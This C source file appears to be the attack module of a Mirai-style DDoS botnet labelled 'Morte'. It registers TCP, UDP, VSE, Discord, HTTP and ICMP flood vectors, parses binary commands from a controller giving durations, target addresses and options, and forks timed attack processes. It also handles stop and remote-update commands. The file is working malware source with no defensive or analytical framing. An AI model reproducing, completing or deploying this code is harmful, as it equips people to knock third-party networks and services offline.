#define _GNU_SOURCE

#ifdef DEBUG
#include <stdio.h>
#endif
#include <stdlib.h>
#include <unistd.h>
#include <signal.h>
#include <errno.h>
#include <sys/wait.h>

#include "headers/includes.h"
#include "headers/attack.h"
#include "headers/rand.h"
#include "headers/util.h"
#include "headers/update.h"
#include "headers/killer.h"

uint8_t methods_len = 0;
struct attack_method **methods = NULL;
int attack_ongoing[ATTACK_CONCURRENT_MAX] = {0};

BOOL attack_init(void)
{
    int i;
    add_attack(ATK_VEC_TCPFLOOD, (ATTACK_FUNC)attack_tcpflood);
    add_attack(ATK_VEC_TCPBOOM, (ATTACK_FUNC)attack_tcpboom);
    add_attack(ATK_VEC_TCPKILLER, (ATTACK_FUNC)attack_tcpkiller);
    add_attack(ATK_VEC_TCPBYPASS, (ATTACK_FUNC)attack_tcpbypass);
    add_attack(ATK_VEC_OVHTCP, (ATTACK_FUNC)attack_ovhtcp);

    add_attack(ATK_VEC_UDPFLOOD, (ATTACK_FUNC)attack_udpflood);
    add_attack(ATK_VEC_UDPBYPASS, (ATTACK_FUNC)attack_udpbypass);
    add_attack(ATK_VEC_VSE, (ATTACK_FUNC)attack_vse);
    add_attack(ATK_VEC_DISCORD, (ATTACK_FUNC)attack_discord);

    add_attack(ATK_VEC_HTTP, (ATTACK_FUNC)attack_app_http);

    add_attack(ATK_VEC_ICMPFLOOD, (ATTACK_FUNC)attack_icmpflood);
    return TRUE;
}

void attack_kill_all(void) {
    int i;
    for (i = 0; i < ATTACK_CONCURRENT_MAX; i++) {
        if (attack_ongoing[i] != 0) {
            kill(attack_ongoing[i], SIGKILL);
            waitpid(attack_ongoing[i], NULL, 0);
            attack_ongoing[i] = 0;
        }
    }
}


void attack_parse(char *buf, int len)
{
    int i;
    uint32_t duration;
    ATTACK_VECTOR vector;
    uint8_t targs_len, opts_len;
    struct attack_target *targs = NULL;
    struct attack_option *opts = NULL;

    if (len < sizeof(uint32_t))
        goto cleanup;
    duration = ntohl(*((uint32_t *)buf));
    buf += sizeof(uint32_t);
    len -= sizeof(uint32_t);

    if (len == 0)
        goto cleanup;
    vector = (ATTACK_VECTOR)*buf++;
    len -= sizeof(uint8_t);

    if (vector == 255)
    {
#ifdef DEBUG
        printf("[Morte_attack] Stop attack\n");
#endif
        attack_kill_all();
        return;
    }

    if (vector == 254)
    {
#ifdef DEBUG
        printf("[Morte_attack] Update command received\n");
#endif
        handle_update(buf, len);
        return;
    }
    
    if (len == 0)
        goto cleanup;
    targs_len = (uint8_t)*buf++;
    len -= sizeof(uint8_t);
    if (targs_len == 0)
        goto cleanup;

    if (len < ((sizeof(ipv4_t) + sizeof(uint8_t)) * targs_len))
        goto cleanup;
    targs = calloc(targs_len, sizeof(struct attack_target));
    for (i = 0; i < targs_len; i++)
    {
        targs[i].addr = *((ipv4_t *)buf);
        buf += sizeof(ipv4_t);
        targs[i].netmask = (uint8_t)*buf++;
        len -= (sizeof(ipv4_t) + sizeof(uint8_t));

        targs[i].sock_addr.sin_family = AF_INET;
        targs[i].sock_addr.sin_addr.s_addr = targs[i].addr;
    }

    if (len < sizeof(uint8_t))
        goto cleanup;
    opts_len = (uint8_t)*buf++;
    len -= sizeof(uint8_t);

    if (opts_len > 0)
    {
        opts = calloc(opts_len, sizeof(struct attack_option));
        for (i = 0; i < opts_len; i++)
        {
            uint8_t val_len;

            if (len < sizeof(uint8_t))
                goto cleanup;
            opts[i].key = (uint8_t)*buf++;
            len -= sizeof(uint8_t);

            if (len < sizeof(uint8_t))
                goto cleanup;
            val_len = (uint8_t)*buf++;
            len -= sizeof(uint8_t);

            if (len < val_len)
                goto cleanup;
            opts[i].val = calloc(val_len + 1, sizeof(char));
            util_memcpy(opts[i].val, buf, val_len);
            buf += val_len;
            len -= val_len;
        }
    }

    errno = 0;
    attack_start(duration, vector, targs_len, targs, opts_len, opts);

cleanup:
    if (targs != NULL)
        free(targs);
    if (opts != NULL)
        free_opts(opts, opts_len);
}

void attack_start(int duration, ATTACK_VECTOR vector, uint8_t targs_len, struct attack_target *targs, uint8_t opts_len, struct attack_option *opts)
{
    int pid1, pid2, i;

    pid1 = fork();
    if (pid1 == -1)
        return;

    if (pid1 > 0)
    {
        for (i = 0; i < ATTACK_CONCURRENT_MAX; i++)
        {
            if (attack_ongoing[i] == 0)
            {
                attack_ongoing[i] = pid1;
                break;
            }
        }
        return;
    }

    pid2 = fork();
    if (pid2 == -1)
        exit(0);
    else if (pid2 == 0)
    {
        sleep(duration);
        kill(getppid(), 9);
        exit(0);
    }
    else
    {
        for (i = 0; i < methods_len; i++)
        {
            if (methods[i]->vector == vector)
            {
                methods[i]->func(targs_len, targs, opts_len, opts);
                break;
            }
        }

        exit(0);
    }
}

char *attack_get_opt_str(uint8_t opts_len, struct attack_option *opts, uint8_t opt, char *def)
{
    int i;

    for (i = 0; i < opts_len; i++)
    {
        if (opts[i].key == opt)
            return opts[i].val;
    }

    return def;
}

int attack_get_opt_int(uint8_t opts_len, struct attack_option *opts, uint8_t opt, int def)
{
    char *val = attack_get_opt_str(opts_len, opts, opt, NULL);

    if (val == NULL)
        return def;
    else
        return util_atoi(val, 10);
}

uint32_t attack_get_opt_ip(uint8_t opts_len, struct attack_option *opts, uint8_t opt, uint32_t def)
{
    char *val = attack_get_opt_str(opts_len, opts, opt, NULL);

    if (val == NULL)
        return def;
    else
        return inet_addr(val);
}

static void add_attack(ATTACK_VECTOR vector, ATTACK_FUNC func)
{
    struct attack_method *method = calloc(1, sizeof (struct attack_method));

    method->vector = vector;
    method->func = func;

    methods = realloc(methods, (methods_len + 1) * sizeof (struct attack_method *));
    methods[methods_len++] = method;
}

static void free_opts(struct attack_option *opts, int len)
{
    int i;

    if (opts == NULL)
        return;

    for (i = 0; i < len; i++)
    {
        if (opts[i].val != NULL)
            free(opts[i].val);
    }
    free(opts);
}
